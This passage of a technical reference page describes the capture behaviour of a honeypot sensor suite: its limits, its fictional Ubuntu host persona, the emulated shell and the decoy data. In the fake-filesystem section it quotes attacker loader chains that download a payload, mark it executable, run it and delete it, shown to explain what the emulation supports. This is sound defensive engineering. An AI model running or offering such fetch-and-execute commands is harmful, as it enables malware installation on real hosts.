<!--
title: Sensor behavior reference
audience: all
status: current
owner: maintainer
applies-to: 1.0.0 (tag v1.0.0)
last-verified: 2026-10-14
-->

# Sensor behavior reference

Per-protocol capture behavior for the Propolis sensor layer: what each sensor
impersonates, what it captures, which events it emits, and the shared framework
knobs that bound every capture.

There are **12 sensor crates covering 15 protocols** (the `cred` sensor serves
VNC, MySQL, MSSQL, PostgreSQL, and MongoDB from one binary).

**Canonical owners referenced here.** This page owns *capture behavior*. It does
not restate values owned elsewhere:

- Env-var names, exact defaults, bounds, and fail behavior:
  [`environment-variables.md`](environment-variables.md).
- Ports and binds: [`ports-and-protocols.md`](ports-and-protocols.md).
- Filesystem paths (log/spool/host-key locations):
  [`filesystem-paths.md`](filesystem-paths.md).
- Signal types, event fields, and weights:
  [`events-and-signals.md`](events-and-signals.md).

> **No compiled-in listen port.** No sensor hardcodes a port. Each takes its bind
> address from a required env var and refuses to start if absent. The
> "conventional" ports named below (SSH 22, Telnet 23, and so on) appear only in
> persona strings and comments; the actual bind is whatever the deploy units
> supply. Any mapping of a sensor to its conventional port is `[inferred]`.

## Shared wire contract

Every sensor emits the frozen NDJSON `SensorEvent` record defined in `sensor-wire`
(`crates/sensor-wire/src/lib.rs#SensorEvent`): `v`, `source_ip`, `wan_ip` (nullable),
`sensor`, `signal_type`, `protocol`, `authenticated`, `observed_at` (RFC 3339),
`metadata` (JSON), `sample` (optional `SampleRef`), `session_id` (optional),
`occurrence_id` (optional). Wire
version is `1` (`crates/sensor-wire/src/lib.rs#WIRE_VERSION`). A captured sample is referenced by
`SampleRef { sha256, size, orig_name, capture_id }` (`crates/sensor-wire/src/lib.rs#SampleRef`); `orig_name` is a sanitized
indicator string, never a path component. Signal-type and protocol constants are
owned by [`events-and-signals.md`](events-and-signals.md).

## Shared framework knobs

All sensors are built on `sensor-framework`. The knobs below are properties of the
capture machinery, not of any one protocol.

### Connection bounds

`ConnectionBounds` (`crates/sensor-framework/src/bounds.rs#ConnectionBounds`) carries
`read_timeout`, `idle_timeout`, `max_duration`, `max_captured_bytes`, and
`max_concurrent`. The struct is **shape only**; concrete values are set per-sensor
in each `main.rs` and are overridable by env var (owned by
[`environment-variables.md`](environment-variables.md)). `max_duration` and
`max_concurrent` are enforced by the listener; the read/idle timeouts and
`max_captured_bytes` are enforced by each handler's read loop.

A connection accepted past `max_concurrent` is refused immediately (socket closed,
not queued) (`crates/sensor-framework/src/bounds.rs#ConnectionBounds`). Every bound is validated at startup through
the one set of typed readers every sensor uses (`crates/sensor-framework/src/env.rs#Env`): a
present-but-zero, negative or unparseable value is rejected and the process refuses to start,
naming the variable and quoting the value ("zero never means unlimited"). `sensor-smtp` and
`sensor-cred` used to fall back to the default on such a value; they no longer do.

Common defaults across the internet-facing TCP sensors are `read_timeout`
30000&nbsp;ms, `idle_timeout` 60000&nbsp;ms, `max_duration` 600&nbsp;s,
`max_captured_bytes` 1_000_000 (ssh: 16_777_216, the spool's per-file cap), `max_concurrent` 256 (verified
`crates/sensor-ssh/src/main.rs#DEFAULT_READ_TIMEOUT_MS`, `crates/sensor-ssh/src/main.rs#DEFAULT_IDLE_TIMEOUT_MS`, `crates/sensor-ssh/src/main.rs#DEFAULT_MAX_DURATION_SECS`, `crates/sensor-ssh/src/main.rs#DEFAULT_MAX_CAPTURED_BYTES`, `crates/sensor-ssh/src/main.rs#DEFAULT_MAX_CONCURRENT`). Per-sensor deviations are noted in the
protocol table below; the canonical values live in
[`environment-variables.md`](environment-variables.md).

### Listener model

`run_tcp_listener` (`crates/sensor-framework/src/listener.rs#run_tcp_listener`) binds one TCP
address, spawns an accept loop, enforces `max_concurrent` with a
`tokio::sync::Semaphore` (`crates/sensor-framework/src/listener.rs#run_tcp_listener`), and wraps each handler future in
`tokio::time::timeout(max_duration, fut)` (`crates/sensor-framework/src/listener.rs#run_tcp_listener`). Each connection gets a fresh
`uuid::Uuid::now_v7()` session id (`crates/sensor-framework/src/listener.rs#run_tcp_listener`).

- **Panic isolation:** each connection handler runs in its own `tokio::spawn`; a
  panicking handler is caught, logged, and never crashes the accept loop
  (`crates/sensor-framework/src/listener.rs#run_tcp_listener`).
- **Accept-error backoff:** `ACCEPT_ERROR_BACKOFF = 20ms` between transient accept
  errors (`crates/sensor-framework/src/listener.rs#ACCEPT_ERROR_BACKOFF`).
- **UDP** (`run_udp_listener`, `crates/sensor-framework/src/listener.rs#run_udp_listener`): `UDP_MAX_DATAGRAM = 65536` buffer;
  **the socket is never handed to the handler**, so a UDP sensor cannot answer a
  probe by construction (`crates/sensor-framework/src/listener.rs#run_udp_listener`). Each datagram runs in its own bounded task.
  The two deliberate exceptions are `sensor-tftp` and `sensor-dns`, which do not use this
  listener: `sensor-tftp` owns a request socket that only receives and a per-transfer socket
  whose every send passes a byte budget (see [sensor-tftp](#sensor-tftp)), and `sensor-dns`
  answers each query with a reply no larger than the query, through one guarded send (see
  [sensor-dns](#sensor-dns)).
- **Dual-stack normalization** (`normalize_dual_stack`, `crates/sensor-framework/src/listener.rs#normalize_dual_stack`): maps
  `::ffff:a.b.c.d` down to plain IPv4 (port preserved) before WAN resolution, so a
  plain-IPv4 WAN map matches a dual-stack peer.
- `shutdown_signal()` resolves on SIGINT or (Unix) SIGTERM (`crates/sensor-framework/src/listener.rs#shutdown_signal`).
- **Shutdown of a capturing sensor** (ssh, telnet, adb, ftp, mqtt, tftp): after the listeners are
  stopped, `CaptureHandoff::drain` (`crates/sensor-framework/src/handoff.rs#CaptureHandoff::drain`)
  ends the live connections first, then the queue, inside `SHUTDOWN_DRAIN_TIMEOUT` (10 s). A
  connection gets a grace of at most 3 s (a quarter of the timeout if smaller) to finish; one
  still open is cancelled and awaited for at most another quarter, which makes its capture guard
  submit what it had buffered. That capture is stored and emitted with `complete` false and
  `end_reason` `session_cancelled`. The rest of the timeout drains the queue. A listener only
  takes part if it was started with the hand-off's tracker (`run_tcp_listener_tracked`,
  `run_tls_listener_tracked`, or tftp's own request loop); the drain logs a WARN naming the count
  when connections or queued jobs could not be finished in time.

### WAN attribution

`WanResolver` (`crates/sensor-framework/src/wan.rs#WanResolver::new`, `crates/sensor-framework/src/wan.rs#WanResolver::resolve`) maps the local bound
address a connection landed on to the operator's WAN IP. An unmapped local address
resolves to `None`, and the event's `wan_ip` is null (a documented case, not an
error). No-NAT deployments carry an identity entry (local == WAN) (`crates/sensor-framework/src/wan.rs#WanResolver::new`).

### Persona (single fictional host)

One coherent host identity is resolved from `persona.rs` so no two sensors
contradict each other (`crates/sensor-framework/src/persona.rs`): **Ubuntu
22.04.4 LTS "Jammy Jellyfish"**, kernel `5.15.0-91-generic`, `#101-Ubuntu SMP`,
`x86_64` (`crates/sensor-framework/src/persona.rs#OS_PRETTY`, `crates/sensor-framework/src/persona.rs#OS_VERSION`, `crates/sensor-framework/src/persona.rs#KERNEL_RELEASE`, `crates/sensor-framework/src/persona.rs#KERNEL_BUILD`, `crates/sensor-framework/src/persona.rs#ARCH`). Default hostname is `server01`, overridable with
`PROPOLIS_HOSTNAME` (`crates/sensor-framework/src/persona.rs#DEFAULT_HOSTNAME`, `crates/sensor-framework/src/persona.rs#ENV_HOSTNAME`, `crates/sensor-framework/src/persona.rs#hostname`). The SSH banner default is
`OpenSSH_8.9p1 Ubuntu-3ubuntu0.7` (`crates/sensor-framework/src/persona.rs#OPENSSH_VERSION`). Helpers produce a consistent
`uname -a` string and `/proc/version`; the shell builds its
`root@<host>:<cwd>#` prompt from that identity and its current state
(`crates/sensor-framework/src/persona.rs#uname_all`, `crates/sensor-framework/src/persona.rs#proc_version`, `crates/sensor-framework/src/shell/mod.rs#FakeShell::prompt`).

`sensor-adb` resolves a **second** identity from the same file: a rooted Nexus 5 on
Android 6.0.1 (build M4B30Z, kernel 3.4.0, armv7l). ADB is Android's own debug
protocol, so the device the CNXN banner announces, the `adb shell` prompt, `uname`,
`/system/build.prop` and the filesystem all come from that half, and the banner cannot
drift from the shell the way it had. The device is rooted, which is why it grants a root
shell over ADB and carries busybox and `su`.

### Fake filesystem

`fakefs.rs` is an in-memory static snapshot, fresh per session, with no real
filesystem underneath, so path traversal is structurally impossible
(`crates/sensor-framework/src/fakefs.rs`). It serves canned `/etc/hostname`,
`/etc/passwd` and `/etc/group` (a stock 22.04 cloud image's system accounts plus `ubuntu`
uid 1000 and `lxd`, `crates/sensor-framework/src/etc.rs#PASSWD`), `/etc/shadow` and
`/etc/gshadow` (mode 0640, group `shadow`; root's yescrypt-shaped hash is random per process
and hashes no password, `crates/sensor-framework/src/etc.rs#root_password_hash`),
`/etc/hosts` (loopback and IPv6 multicast only - no routable IPs), `/etc/os-release` (a link
to `../usr/lib/os-release`, as on 22.04), the installer's static netplan file
(`/etc/netplan/00-installer-config.yaml`, RFC 1918 address), `/etc/default/locale`, root's
`.bashrc` and `.profile` (the stock ones), `/proc/version`, `/proc/cpuinfo` (Intel Xeon
E5-2686 v4, 1 core, every field a real one lists), `/proc/meminfo`, and one mount table
behind `/proc/mounts`, `/proc/self/mounts`, `/etc/mtab`, `/proc/self/mountinfo` and the
shell's `mount` (a stock Ubuntu cloud image on `/dev/root`, the Xen disk `xvda`; every mount
point it names is a directory the shell will enter). A file the session writes carries the
session clock's time, so `ls -l` dates it now. Directories include `/`, `/tmp`, `/root`, `/etc`,
`/home/ubuntu`, the loader-probed `/var/run`, `/mnt`, `/usr`, `/dev`, `/dev/shm`, and the
`/sys`, `/run` and `/boot` subtrees the mount table names. The Ubuntu persona has the 84
executables recorded from a real Ubuntu 22.04 (`/bin/busybox`, `/bin/ls`, `/bin/echo`,
`/bin/cat`, `/bin/bash`, `/usr/bin/wget` and the rest of `BINARIES`,
`crates/sensor-framework/src/binaries.rs#BINARIES`; `/bin/sh` is a link to dash), each a
synthetic ELF image: the first 64 bytes a real one starts with, then a body generated from that
header out to its real size (`crates/sensor-framework/src/elf_body.rs`), so a probe that reads
the header or the length sees what Ubuntu shows and `cp /bin/busybox x` has something to copy.

The body is laid out the way the GNU toolchain lays out a binary with that header's counts and
offsets, so the tools an attacker inspects a binary with agree with it: `readelf -lhSdV
--dyn-syms` reads it without a warning, `file` calls every image but busybox an "ELF 64-bit LSB
pie executable, x86-64, ... dynamically linked, interpreter /lib64/ld-linux-x86-64.so.2,
BuildID[sha1]=..., for GNU/Linux 3.2.0, stripped" and busybox (whose recorded header is a static
`ET_EXEC`) "statically linked", `strings` opens on the loader path, the imported libc names,
`libc.so.6` and its `GLIBC_2.x` versions and finds the program's usage line further in, and
`objdump -d` decodes `endbr64` at the entry point and names the PLT stubs (`strerror@plt`);
`crates/sensor-framework/examples/elf_image.rs` writes one image to a file to run them on. It has
a program header table that matches the sections, `.interp`, a per-binary GNU build ID,
`.dynsym`/`.dynstr`/version tables importing real libc symbol names under their glibc versions,
relocations, `.dynamic`, a `.rodata` of short usage and error strings for that program, zero
padding at alignment boundaries, a `.text` of instruction-shaped noise seeded per binary (it
decodes and means nothing; no real code is shipped and none runs), and the section header table
at the recorded `e_shoff`. Each byte is computed from the image and its offset in constant time
and memory, nothing is stored, and every binary differs from every other (`true` and `false`,
which share a header and size, included); the digest of each is the same in every session
(`crates/sensor-framework/src/binaries.rs#GOLDEN_SHA256`). The images are generated data, never
a file of the host, and nothing runs them. `/bin/ls` holds its first newline at 409 (as the
recorded `head -n 1` shows); busybox and `ip` hold theirs in the recorded header, and every other
image past it, where its layout puts it. `/proc/self/exe` is the executable of the process that
opens it: an applet of `busybox` reads busybox, a direct `cat` reads cat, a redirection the
shell opens (`cat < /proc/self/exe`) and `/proc/$$/exe` read bash (dash in a shell opened
with `sh`). The phone's binaries stay stubs and it has no `/proc/self/exe`. A copy of the
busybox image runs as a renamed busybox does: `.bb: applet not found` (127), or the
multi-call binary when the copy's name begins `busybox`. A copy of any other modeled binary
runs as that binary (`cp /bin/dash /tmp/x; /tmp/x -c CMD` is `sh -c CMD`), and a file the
session wrote runs as itself whatever its name: `/tmp/w` is the attacker's file, never `w`
(`crates/sensor-framework/src/shell/mod.rs#FakeShell::run_saved_executable`).

`FakeFs::android()` is the same machinery over the phone's filesystem: `/system` (mounted
read-only, so a write there is refused as on a real device), `/system/bin`,
`/system/xbin/busybox`, `/data/local/tmp` and `/sdcard` (the two directories an ADB
dropper writes to), `/default.prop`, `/system/build.prop` and an Android mount table. The phone
is a rooted device, so files a shell writes belong to `root` and carry the session clock as their
modification time, as `id` and the prompt say.

The snapshot is **writable for the length of one session**: a bare redirection, a fetch
that saves to a file, `cp`, `mkdir` and `rm` all change what the rest of that session
sees, and `chmod` marks a file executable so running it succeeds. That is what lets a
loader chain behave: `>/tmp/d && chmod 777 /tmp/d && /tmp/d && cd /tmp/` completes, and
`wget URL -O x; chmod 777 x; ./x; rm -rf x` finds its payload at every step and leaves
nothing behind. Nothing persists between sessions.

### Persona fidelity

The Ubuntu persona is one host that every command describes the same way, because each
fact has one source that every reader consults. A fingerprinting survey compares answers
across commands, so the agreement is the property, not any single format:

- **Processes.** One table (`crates/sensor-framework/src/shell/procs.rs#FakeShell::process_table`)
  holds a 22.04 server's kernel threads and services with their owners, priorities and start
  times. `ps`, `top`, `pgrep`, `pidof`, the `/proc/<pid>` tree, `/proc/loadavg`'s task count,
  and `systemctl status`'s main PID, memory and command line all read it.
- **Time.** One boot time and load figure (`crates/sensor-framework/src/shell/hostinfo.rs#uptime_secs`)
  behind `uptime`, `uptime -p`, `/proc/uptime`, `/proc/loadavg`, `top`'s header, `w` and the
  `START` and `since` of every process and unit. A file the session writes carries the session
  clock's time.
- **Network.** One model behind `ip addr`, `ip route`, `hostname -I`, `ss`, `/proc/net/*` and
  `lshw -C network` (the MAC and address `ip link` shows). `ss` lists resolved's stub on
  `127.0.0.53`, sshd, and the portal's nginx, MySQL, PostgreSQL and Redis, in iproute2 5.15's recorded layout.
- **Units.** A service is running exactly when its main process is a row of the table; whether
  it is enabled is the symlink under `/etc/systemd/system/*.wants` the filesystem holds, so
  `systemctl enable`/`disable` change what `is-enabled` and `ls` read. A unit file the session
  writes loads from where it was written, `enable` links it with systemd's own messages, and it
  stays `inactive (dead)`: nothing is ever started
  (`crates/sensor-framework/src/shell/admin.rs#FakeShell::cmd_systemctl`).
- **Scheduled jobs.** `crontab` reads and writes `/var/spool/cron/crontabs/root` with the header
  Debian's cron writes and its recorded validation errors, so `crontab -l`, `cat` and `ls -l`
  agree (`crates/sensor-framework/src/shell/admin.rs#FakeShell::cmd_crontab`).
- **Packages.** One package database (`crates/sensor-framework/src/packages.rs#installed`),
  recorded from a 22.04 server install, behind `dpkg -l`, `dpkg -s`, `apt list` and apt's
  install and upgrade answers. `openssh-*` is at the version the SSH banner announces and that
  `ssh -V` prints. Nothing is ever fetched or installed: `apt update` reports the indexes
  unchanged, `install` of an installed package is "already the newest version" and of anything
  else "Unable to locate package"
  (`crates/sensor-framework/src/shell/pkg.rs#FakeShell::cmd_apt`).
- **Hardware.** `/proc/cpuinfo`, `nproc`, `top`'s CPU line, `lspci`, `lshw` and the `xvda` disk
  describe one Xen guest with one Xeon E5-2686 v4
  (`crates/sensor-framework/src/shell/hw.rs#FakeShell::cmd_lspci`).
- **Accounts and logins.** `/etc/passwd`, `/etc/group`, `/etc/shadow` (root's hash is random
  per process and hashes no password) and `getent` agree; an SSH exec logs nobody in, so
  `who` is empty and `uptime` says `0 users`, while an interactive login is the one user
  `who` and `w` show, from the session's own peer address.

Formats were recorded on 2026-10-07 from a systemd-booted `ubuntu:22.04` reference (coreutils
8.32, procps-ng 3.3.17, iproute2 5.15, systemd 249, OpenSSH 8.9p1, dpkg 1.21.1, apt 2.4.14,
cron 3.0pl1); what could not be recorded there (the reference ran on other hardware and could
not send ICMP) is marked `[unverified]` where the code defines it.

### The made-up business

HTTP, MySQL, PostgreSQL and Redis show one small customer portal (`crates/sensor-framework/src/decoy.rs#tables`):
12 users, one order a day, and a settings table. It is generated from the persona's hostname, so sites
differ and a site stays the same across restarts. Mail addresses are under `.internal`, the password
hashes match no password, and the only secrets are canaries.

Inside the SSH and telnet shell the same business runs on the host: nginx, php-fpm, MySQL, PostgreSQL
and Redis are in the process table, the sockets, the units, the packages (at the versions the sensors' banners give)
and `/etc/passwd`. Their configuration is under `/etc`, and the site is in `/var/www/portal`
(`crates/sensor-framework/src/portal_files.rs#FILES`), whose `.env` and `.git/config` are the ones the
same address reads over HTTP. The shell shows them whichever sensors a site runs.

`mysql`, `mysqldump`, `psql` and `redis-cli` answer from the made-up data and connect nowhere; another
host is unreachable (`crates/sensor-framework/src/shell/dbclient.rs#FakeShell::cmd_mysql`). At a terminal
`mysql`, `psql` and `redis-cli` open their own prompt, and each line typed there is one `honeypot_command_exec`. A
password typed at a client's prompt is neither echoed nor kept: it is compared with the canaries and
dropped (`crates/sensor-framework/src/shell/dbclient.rs#FakeShell::take_password`).

What one client changes, the next one started in the same shell finds changed; the sensors on the real
ports, and other sessions, do not. MySQL's table files hold the rows as text, and the logs of nginx,
MySQL, PostgreSQL and Redis run from the server's start in the process table up to now
(`crates/sensor-framework/src/shell/portal_state.rs#FakeShell::portal_nodes`). The access log names only
addresses of the persona's own network, since any public one would be somebody's.

`pg_dump` and `pg_dumpall` write the same databases as plain scripts
(`crates/sensor-framework/src/decoy_pg.rs#Session::dump`).

**What a fingerprint script asks** is answered from one set of files
(`crates/sensor-framework/src/host_files.rs#FILES`): `/proc/sys`, `/proc/cmdline`, `/proc/stat`, the DMI and
Xen files under `/sys`, `/etc/debian_version` and the rest of a stock `/etc`, `syslog` and `auth.log`
with the intruder's own login. `lscpu`, `lsblk`, `lsmod`, `sysctl`, `lsb_release`, `hostnamectl`, `last`
and `systemd-detect-virt` read the same files. The machine and boot ids are a digest of the real
machine's id, so each site shows its own and none shows the real one.

**`su`** opens a shell as an account of `/etc/passwd`: `id`, the prompt and the environment follow
it, files are held to their permissions, and `apt`, `systemctl` and `mount` refuse it as they refuse
anyone but root (`crates/sensor-framework/src/shell/account.rs#FakeShell::needs_root`). From such an
account, `su` asks for a password and takes any. The password is compared with the planted
credentials and dropped, as at the login.

**An address that comes back finds what it changed** for six hours after the change
(`crates/sensor-framework/src/returning.rs#KEPT_FOR`): dropped and created tables, Redis keys, and the
files a shell wrote or removed. Every other address sees the host as it was built. Files are
kept in the sensor's memory, bounded in number and size, and are gone when it restarts. Files over 128 KiB are not kept
(the spool has them), and a shipped directory such as `/tmp` is always back. PostgreSQL's
`ROLLBACK` undoes what its transaction changed, and an open transaction is not kept.

**The sensors show one host.** `cred`, `redis`, `ssh`, `telnet` and `http` tell each other what an
address changed (`crates/sensor-framework/src/shared.rs`), so a table dropped through the MySQL port is
gone from the SSH shell's `mysql`, and the shell's `/var/log/nginx/access.log` has the intruder's own
HTTP requests. Each appends to one file under `/var/lib/propolis/shared` that only it can write, of at
most 512 KiB and 16 KiB a second on average. A value under a password-like name is left out, and so are
captured files. What this means for isolation is in
[filesystem and database protections](../security/filesystem-and-db-protections.md#what-the-sensors-share).
Without the directory a sensor logs one line and remembers on its own.

**`chmod`, `chown` and `chgrp`** change what `ls -l` shows and what an account may do, on the intruder's
files and on shipped ones (`crates/sensor-framework/src/shell/modes.rs`). `/etc/ssh` holds one host key
pair (`crates/sensor-framework/src/host_files.rs#ssh_host_key`): over SSH the public half is the key the
port presents. The private half is made up in every sensor and matches nothing; the sensor's own
secret never enters the shell.

Known gaps: a database connection already open does not see what another one changes, files are
not shared between the SSH and Telnet shells, and the Telnet shell's host key is a made-up one that is
not the SSH port's.

### Fake shell (SSH, Telnet, ADB)

`shell/mod.rs` presents interactive and one-shot shells shared by SSH, Telnet, and ADB
(`crates/sensor-framework/src/shell/mod.rs`). It is **never-exec and no-fetch by
construction**: there is no process-spawn API and no HTTP/network-fetch client
anywhere in the crate; `wget`/`curl` return canned transcripts with zero network
I/O (`crates/sensor-framework/src/shell/mod.rs`). This is asserted by `never_exec_static_check` and
`workspace_lockfile_has_no_http_client_crate` in
`crates/sensor-ssh/tests/shell_test.rs`.

- One `honeypot_command_exec` is emitted per non-blank input line, except that a
  binary line or a line past the per-connection cap of 256 commands
  (`MAX_COMMANDS_PER_SESSION`, `crates/sensor-framework/src/shell/mod.rs#MAX_COMMANDS_PER_SESSION`, shared by every shell on the connection through
  `crates/sensor-framework/src/budget.rs#ConnectionBudget`) yields at most one marker event per session
  per flood kind; a blank line produces no event or output (`crates/sensor-framework/src/shell/mod.rs#FakeShell::handle_input`).
  A repeated command past its source network's command-event budget is folded into a summary
  instead ([below](#command-event-budget-ssh-telnet-adb)). The raw
  line is recorded verbatim in
  `metadata.command`, sanitized and capped at `MAX_COMMAND_LEN = 1024` (`crates/sensor-framework/src/shell/mod.rs#MAX_COMMAND_LEN`, `crates/sensor-framework/src/shell/mod.rs#FakeShell::handle_input`).
- If the line is single-byte-XOR obfuscated, `command_decoded` and `xor_key` are
  added to metadata (`crates/sensor-framework/src/shell/mod.rs#FakeShell::handle_input`).
- `metadata.command` collapses every line break into a space. When the command had a break (a
  single trailing terminator does not count), the event also carries `command_lines`: the lines,
  each sanitized, blank lines kept, at most 64 lines and 1024 bytes together
  (`crates/sensor-framework/src/shell/mod.rs#command_lines`). `command_lines_truncated` is `true`
  when lines or bytes were left out. `command` is unchanged, so the campaign indexer, the ATT&CK
  rules and the fingerprints read what they always did; the console renders the lines when the key
  is present. The key is not written for the XOR-decoded form, and events recorded before it
  existed show only the collapsed command. A line that is mostly line breaks (over 30% non-printable
  characters, newlines included) is a `binary` flood marker and carries no lines.
- The command event also carries the shell's `reply`: what the line printed (standard output and
  standard error together, as the bot read it), sanitized per line like a command, at most
  `REPLY_TEXT_CAP = 4096` bytes, with the SHA-256 of the kept text, `len` (everything printed) and
  `truncated` (`crates/sensor-framework/src/shell/mod.rs#reply_ref`). A command that printed nothing
  carries none, and neither does a line left waiting for input (its output is not recorded when it
  later runs). The reply is part of the sensor's own log record; intake folds the digest, length and
  truncation flag into `metadata` (`output_sha256`, `output_len`, `output_truncated`) and stores the
  text once per digest ([shell output table](database.md#shell-output-table)). Intake refuses a
  line whose digest is not the text's, whose text is over the cap or holds a NUL.
- One `ConnectionBudget` per connection (`crates/sensor-framework/src/budget.rs#ConnectionBudget`, limits in `crates/sensor-framework/src/budget.rs#BudgetLimits::standard`)
  bounds what a session can make the sensor hold or send: 192 KiB of created file content and 4096
  created nodes (a removed file's slot is not freed), 64 recorded downloads per connection and 8 per
  line, 16 MiB written to the peer, and per input line a work allowance and a re-entry depth of 16.
  A refused write prints the kernel's own `No space left on device`, `File too large` or
  `File name too long` (names over 255 per component or 4096 per path). Past the download cap the
  connection's one `download_cap` marker is emitted and no further `honeypot_file_download` events;
  a refused re-entry, loop or nesting is a silent failure with status 1, never an error string. A connection that has written its 16 MiB is dropped after
  the reply that spent it.
- The work allowance pays for pattern matching by the steps it takes, not the bytes it is given:
  a line runs synchronously on a runtime worker, so a match whose cost grows faster than its
  operands would hold that worker, and every session sharing it, for as long as it ran. Glob
  patterns (`case`, pathname expansion, `find -name`/`-path`, `dpkg -l`, `apt list`) compile once
  to the pieces between their stars, with each bracket expression reduced to sorted ranges; a
  piece of plain text is found with a linear substring search, and every comparison is a step
  (`crates/sensor-framework/src/shell/glob.rs#FakeShell::glob_matches`). `grep -F` finds a fixed
  string with a two-way searcher (linear in the bytes read, `-i` by lowercasing the needle once
  and each line once), and `grep` charges every search past the first pass over its input, which
  `-o` and `-w` make when they look again from a later offset
  (`crates/sensor-framework/src/shell/grep.rs#FakeShell::cmd_grep`). A match the line cannot pay
  for stops the line there, as when the allowance runs out anywhere else. `pgrep` and `pkill`
  take each pattern alternative's steps (items times text length, plus class range tests) from
  the line's remaining allowance before it runs over the process table
  (`crates/sensor-framework/src/shell/procs.rs#FakeShell::select_charged`).
- The work allowance pays for what a command does, not only for what it prints: a file a command
  reads is charged before it is read, at the one function every file read goes through
  (`crates/sensor-framework/src/shell/read.rs#FakeShell::read_operand`, and `read_charged` for
  the few that read a whole path), and output is charged only beyond what the reads paid, `grep`
  charges each `-e`/`-f` pattern as it compiles it (at most 4,096 patterns and 4 MiB of compiled
  programs, then `grep: memory exhausted`; `awk` charges each `/re/` literal of its program under
  the same caps, then `awk: out of memory`, `crates/sensor-framework/src/shell/awk.rs#Parser`),
  every copy `tee` makes is
  charged before it is made, output that can outgrow its input (`cut --output-delimiter`) stops
  the line once it passes what the line can still pay for, and a count a command is given (`tr`'s `[c*n]`, up to 2^64-2) is
  costed by its constructs, never walked. A line runs synchronously on the sensor's runtime, so
  what its allowance buys is the longest one line can hold a worker.
- A command that loops over its operands pays for each trip before it builds that trip's output:
  a fee of 64 steps (`crates/sensor-framework/src/shell/read.rs#OPERAND_COST`), the operand's
  bytes and the bytes the trip is about to add (`pay_operand`, `push_paid` and `append_paid` in
  the same file), so a line that gives `printenv`, `alias`, `type`, `command -V`, `which`,
  `dpkg -s`, `apt show`, `ls`, `df`, `mv`, `ln`, `touch`, `chmod`, `rm`, `mkdir`, `rmdir`, `kill`,
  `realpath` or `readlink` more operands than the allowance can pay for (about 65,000 at the
  fee alone) ends there, as when the allowance runs out anywhere else, and a reader that goes
  through `read_operand` (`cat`, `head`, `tail`, `wc`, `od`, the checksum tools) pays the fee for
  each file it opens, present or not. A builder whose output outgrows its input stops at what the
  line can still spend: `stat -c`/`--printf` pads a directive with a width up to 4096 bytes, the
  Android `tr` expands ranges and classes (`expand_set`), `pgrep -d` and `pidof -S` place the
  session's delimiter between every two rows, and `chattr` charges each change for each node it
  visits. The configuration files a command consults for its answer (`/etc/passwd`,
  `/etc/group`, `/etc/hosts`, `/proc/meminfo`, `/proc/cpuinfo`) are charged by size on each
  read (`config_bytes`), so a loop of `getent`, `nslookup`, `free`, `nproc` or `ls -l` over a
  file the session grew to its 64 KiB cap stops where a loop of `cat` would. GNU `tr` reads a
  SET in linear time (the search for a closing `:]` or `]` remembers where the last one ended)
  and is charged for the SET's bytes first, `env NAME=VALUE...` finds each name's slot in a hash
  map, and adb charges every Android command's argument bytes before dispatch (the toybox
  option check among them), which keeps one entry per distinct letter.
- On SSH, telnet and ADB the session's own heap is counted too
  (`crates/sensor-framework/src/session_memory.rs`): a line that takes the session past what it
  may hold while a line runs stops at its next step, as when its work allowance runs out (the
  trace notes a memory hit), and a session still holding more than it may keep after a line is
  ended (`end_reason` `memory_limit`). See
  [capacity planning](../operations/capacity-planning.md#session-memory-sensor-ssh-sensor-telnet-sensor-adb-sensor-mqtt).
- A fetch verb the line executes additionally emits `honeypot_file_download` with
  `metadata.url`, capped at `MAX_URL_LEN = 512` (`crates/sensor-framework/src/shell/mod.rs#MAX_URL_LEN`, `crates/sensor-framework/src/shell/fetch.rs#FakeShell::append_downloads`).
- **Standard input.** The sensors run each line through `start_line`
  (`crates/sensor-framework/src/shell/mod.rs#FakeShell::start_line`), which decides by the
  shell's own model of the commands whether the line reads the session's input: it runs the line
  with that input open and empty, and a command that reads past what has arrived (`cat` with no
  file or `-`, `cat > f`, `cat >> f`, `dd` without `if=`, `base64 -d`, `head`, `read`, a bare `sh`
  given a script on a pipe, any of these inside `sh -c '...'`, a `{ }` group or a pipeline's first
  stage) makes the line wait. Everything that run did is rolled back (the shell's state, the
  connection's filesystem and the budget counters its writes moved), so the line runs exactly
  once, by `finish_line`, on the input that arrived. A command that reads no input never waits,
  whatever its name; a here-document, `< file` or a pipe gives a reader its input without the
  session's. The waiting line's `honeypot_command_exec` is emitted at once, without `status`. How
  the input arrives is the sensor's (`crates/sensor-framework/src/held_input.rs#HeldInput`): the
  rest of an SSH exec channel up to its EOF, or what is typed at a terminal, in canonical mode:
  a line reaches the command at Enter, Backspace and Ctrl-U edit the line being typed, Ctrl-D at
  the start of a line is end of input (elsewhere it hands over the line so far), Ctrl-C kills the
  command (status 130, the rest of the line skipped, `^C` echoed), control characters echo as
  `^X`. Input cut off (a closed channel, the session's end) kills the command as a hangup (status
  129) at the read it waited in, keeping what it wrote. The input is bounded by
  `max_captured_bytes` and the capture memory budget; reaching either ends it there and the
  command sees end of file. What the command consumed is captured as `exec_stdin` or
  `shell_stdin` ([events-and-signals.md](events-and-signals.md#capture_reason-and-the-standard-input-keys)).
  At an interactive shell's terminal each Enter reruns the waiting line on the lines typed so far
  with the input still open (`crates/sensor-framework/src/shell/mod.rs#FakeShell::try_finish_line`):
  a line whose readers had all they wanted finishes there, so `read x; echo $x` and `head -n 1`
  answer after their line as a real terminal's do, and the bytes after that Enter are the next
  command. A line that still wants more (`cat > f`) is undone and keeps waiting; it is rerun at
  most `RESUME_ATTEMPTS` (64) times and on at most `RESUME_BYTES` (64 KiB) of input, past which
  it waits for the input to end. Output is sent when the command ends, not as it reads: a typed
  `cat` with no redirection prints its lines after Ctrl-D, not one by one.
- Shell identity is state, not fixed response text (`crates/sensor-framework/src/shell/mod.rs#ShellContext`, `crates/sensor-framework/src/shell/mod.rs#FakeShell::prompt`). An Ubuntu login starts as
  `-bash`, uses the interactive command-not-found handler and a prompt that follows
  the working directory. The persona has the `command-not-found` package, whose handler answers a
  name it has no suggestion for with the bare `f: command not found` (a host without the package
  would print `-bash: f: command not found`). A bash that runs a script has no handler: SSH exec,
  `bash -c`, `bash FILE` and a script on standard input say `bash: line N: f: command not found`,
  naming `$0` and the line, and word syntax errors `bash: -c: line N: syntax error near unexpected
  token `)'` with the offending line quoted after it. SSH exec has no prompt.
  Bare `su`, `sh`, `bash` and `ash` push nested levels; dash levels have their own
  `sh: N:` line counters. `exit` pops one level, and only exiting the outer level
  sets `close_session`. Android starts and nests as mksh with `sh:` diagnostics.
- Input is read as a shell reads it, by a lexer, parser and evaluator
  (`crates/sensor-framework/src/shell/lex.rs`, `crates/sensor-framework/src/shell/parse.rs`,
